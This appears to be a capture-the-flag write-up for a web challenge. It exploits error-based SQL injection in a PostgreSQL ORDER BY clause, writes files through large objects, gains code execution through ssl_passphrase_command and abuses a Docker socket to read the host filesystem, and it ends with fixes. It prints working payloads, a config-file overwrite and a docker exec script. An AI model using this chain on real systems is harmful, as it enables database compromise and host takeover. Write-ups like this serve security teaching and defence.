# Kestrel Rescue Writeup | ReCTF 2026

Category: Web
Difficulty: Insane

Kestrel Rescue is a wildlife intake log, described as a reporting view for staff. the challenge tells us the flag sits outside the web root, so this isnt a dump the database kind of challenge. the flag is on some filesystem we dont have access to yet, and we need to work our way there.

## First look

The page is a table of rescued animals with a small sort form on top. you pick a column, pick a direction, and hit sort. it sends a plain GET to `/report?order=id&sort=asc`.

![kestrel report page](screenshots/01-report.png)

`order` is one of `id, species, status, note, logged_on` and `sort` is `asc` or `desc`. pretty standard sort form.

First thing i did was try some random words into `sort` to see what the server does with it.

```
GET /report?order=id&sort=larp
```

and it gave me this back:

```
ERROR:  syntax error at or near "larp"
LINE 1: SELECT * FROM animals ORDER BY id larp
                                          ^
```

![raw postgres syntax error](screenshots/02-syntax-error.png)

this error tells us two things. first, the query is literally `SELECT * FROM animals ORDER BY {order} {sort}` and my `sort` value got dropped in raw. second, the app isnt catching database errors at all, its printing the raw postgres error straight into the response. the `LINE 1:` format with the caret is postgres.

after another few try and errors, i checked on the limits,

- `order` is whitelisted, a bad value just falls back to `id`, so no injection there.
- `sort` is the one thats concatenated in raw.
- putting a `;` in `sort` gets rejected with `invalid sort`, so no stacked queries.

no stacked queries is annoying but we dont really need them. were injecting into an `ORDER BY`, and `ORDER BY` takes whole scalar expressions, so theres plenty of room to work with.

## Turning the errors into an oracle

since the app leaks raw database errors, every error is basically a free read. if i can make postgres fail because of a value i want to see, it will print that value back at me.

first i wanted to confirm the errors reflect runtime errors and not just parse errors, so i forced a division by zero inside the sort expression.

```
GET /report?order=id&sort=asc, (select 1/0)
```

```
ERROR:  division by zero
```

![division by zero error](screenshots/03-division-zero.png)

voila, we got error-based sql injection. the expression actually ran, blew up, and the error came back in the body. so now i have a `SELECT` oracle sitting in the sort clause.

to read actual data, the easiest way is a bad cast. feed postgres something that cant become a number and it complains with the exact string inside the quotes.

```
GET /report?order=id&sort=asc, (select cast(version() as int))
```

```
ERROR:  invalid input syntax for type integer: "PostgreSQL 16.16 (Debian 16.16-1.pgdg13+1) on x86_64-pc-linux-gnu, compiled by gcc (Debian 14.2.0-19) 14.2.0, 64-bit"
```

![version leaked through a failed cast](screenshots/04-cast-leak.png)

PostgreSQL 16.16, and the leak channel works. whatever i put in that cast comes back.

one small issue, if the value already looks like a number (oids, counts, pids) the cast to int succeeds and i get nothing. so for those i wrap the value in tildes so the cast always fails and i can pull the value out of `~...~`.

```sql
(select cast(chr(126)||(<subquery>)::text||chr(126) as numeric))
-- ERROR: invalid input syntax for type numeric: "~<value>~"
```

with that one pattern i can read anything the database can `SELECT`.

## What the oracle told us

after a few more enumerations using the sqli pattern, we got the following information,

```
current_user          -> app
current_database()    -> kestrel
version()             -> PostgreSQL 16.16
rolsuper of 'app'     -> true
```

`rolsuper = true` is the important one. the app role is a full superuser, which means it can touch the filesystem.

```
pg_read_file, pg_ls_dir, pg_stat_file  -> all work
```

this means we can read thee stuff inside the database. i also dumped the `animals` table just in case, and row 5 had a note in it.

```
id=5, species=badger, status=stable,
note='TICKET-1143 -- not a bird, re-check intake'
```

"not a bird, re-check intake", basically a hint telling us to stop looking at the table and look somewhere else.

## Reading the database container

with `pg_read_file` i went through the init scripts, which are more or less the blueprint of how the box was built.

```
/docker-entrypoint-initdb.d/01-schema.sql
  -> just creates the animals table and the 6 rows. nothing hidden.

/docker-entrypoint-initdb.d/00-ssl.sh
  -> turns ssl on and points postgres at /var/lib/postgresql/ssl/.

/usr/local/bin/kestrel-entrypoint.sh
  -> groupadd -g 109 dockerhost; usermod -aG dockerhost postgres
```

look at the last line guys. the postgres OS user gets added to group `109`, and group `109` is the hosts docker group, which means the postgres user can talk to the docker socket. and after a few more listings and reading the database,

```
/run/docker.sock exists
/usr/local/bin/docker is the real docker CLI
```

then i listed the ssl directory.

```
/var/lib/postgresql/ssl/
  server.key
  server.crt
  server-pass.key   <- encrypted private key
```

`server-pass.key` is an encrypted key sitting right next to the ssl config. it reeks of sus, so i decided to abuse this key.

so the plan goes like this. theres no flag on the db box, but bcs 'app' is a superuser, we can read files, theres an encrypted ssl key to abuse, and postgres can reach the docker socket. so, write a file as postgres, get postgres to run a command, use the docker socket, read the flag off the host.

## Writing files without semicolons

i cant use `;`, so no stacked statements. but function calls are fine, and postgres large objects let you build a file entirely out of function calls.

the only catch is that `ORDER BY` needs to sort by something, and most of the LO functions return `void` or an oid, not a nice text value. so i hide the write inside a `CASE` that always resolves to a real column, which keeps the query valid and lets it commit with my large object left behind.

```sql
(CASE WHEN (SELECT lo_from_bytea(0, decode('<base64>','base64'))) > 0
      THEN note ELSE id::text END)
```

`lo_from_bytea` writes my payload bytes into a new large object and returns its oid (always `> 0`), the `CASE` falls to `note`, and everything commits. no semicolon anywhere.

then i grab the oid of the object i just made with the same cast oracle (using `strpos` instead of `LIKE` so the underscores in my marker dont cause problems).

```sql
(select cast(chr(126)||(
   select oid::text from pg_largeobject_metadata
   where lomowner = (select oid from pg_roles where rolname = current_user)
     and strpos(encode(lo_get(oid),'escape'), '<unique marker>') > 0
   order by oid desc limit 1
 )||chr(126) as numeric))
```

and `lo_export` writes the bytes to disk. one thing that cost me a bit of time here, `lo_export` has to be in a separate request from the `lo_from_bytea`, because it cant see an object created in the same statement snapshot (the app commits after each request). once i split them into two requests it worked.

## RCE via ssl_passphrase_command

this is where the encrypted key comes to play.

when postgres has `ssl = on` and the key file is encrypted, it needs a passphrase to unlock it, and you can tell it how to get that passphrase with `ssl_passphrase_command`. postgres runs that as a shell command, as the postgres OS user. and the useful part is that it runs the command even if the passphrase ends up being wrong, so it doesnt matter that i cant actually decrypt the key, i just need postgres to try.

so i made two more large objects and exported them. the first one is a script.

```sh
/usr/local/bin/docker exec web-kestrel-web-1 sh -c \
"find /host -maxdepth 6 -type f -iname '*flag*' -size -256k \
 -exec grep -aohE 'rectf26[{][^}]+[}]' {} + 2>/dev/null | sort -u" \
 > /var/lib/postgresql/data/pwn.out 2>&1
exit 0
```

the web container already has the host root mounted at `/host`, so this tells docker (over the socket) to search it for anything that looks like `rectf26{...}` and write the result into a file i can read later. the `exit 0` keeps the passphrase callback clean.

the second one is a config file written to `/var/lib/postgresql/data/postgresql.auto.conf`, pointing the ssl setup at the encrypted key so the callback actually fires.

```ini
ssl = on
ssl_cert_file = '/var/lib/postgresql/ssl/server.crt'
ssl_key_file = '/var/lib/postgresql/ssl/server-pass.key'
ssl_passphrase_command = 'sh /var/lib/postgresql/data/pwn.sh'
ssl_passphrase_command_supports_reload = 'on'
```

then i trigger the reload with `pg_reload_conf()`, which rereads the config, and because the key is encrypted it runs my passphrase command.

```
GET /report?order=id&sort=asc, (select pg_reload_conf())
```

to keep it clean i exported both files and reloaded in one committing CTE.

```sql
(WITH a AS MATERIALIZED (SELECT lo_export(<script_oid>, '/var/lib/postgresql/data/pwn.sh')),
      b AS MATERIALIZED (SELECT lo_export(<conf_oid>, '/var/lib/postgresql/data/postgresql.auto.conf') FROM a),
      d AS MATERIALIZED (SELECT pg_reload_conf() FROM b)
 SELECT note FROM animals, d LIMIT 1)
```

the `FROM animals, d` matters, postgres skips CTEs that nothing references, so you have to actually pull `d` into the final select or the reload just never happens. took me hours reading blogs and the hacktricks site to figure out what was wrong. even my deepseek chat missed this.

## Reading the flag

postgres ran the command, docker searched the host, and the output landed in `pwn.out`. all thats left is to read it back through the same error oracle i had been using the whole time.

```sql
(select cast(chr(126)||(
   select substr(pg_read_file('/var/lib/postgresql/data/pwn.out'),1,1000)
 )||chr(126) as numeric))
```

and well would you look at that,

```
rectf26{0rd3r_by_t0_c0nf1g_t0_d0ck3r_s0ck_r00t}
```

---

### Patching the vulnerability

the root cause here isnt one single bug, its a few small weak spots that line up into a full host takeover. breaking the first link is enough to kill the whole chain.

the main culprit is the raw `sort` concatenation. instead of pasting it in, map the direction to a literal `ASC` or `DESC`, the same way `order` is already whitelisted.

```python
# before: ORDER BY {order} {sort} with sort pasted in raw
# after:
direction = "ASC" if sort.lower() == "asc" else "DESC"
query = f"SELECT * FROM animals ORDER BY {safe_order} {direction}"
```

that alone kills the injection and everything after it. a few more things worth fixing on top of that,

- stop returning raw database errors. catch the exception, log it on the server, and send back a generic message. no raw error means no read oracle.
- the app role shouldnt be a superuser. a plain select only role cant call `pg_read_file`, `lo_export`, or write config files. this is the biggest over privilege on the box.
- dont mount the docker socket into a database container, and dont put the db user in the host docker group. thats the step that turns "read some files" into "root on the host".
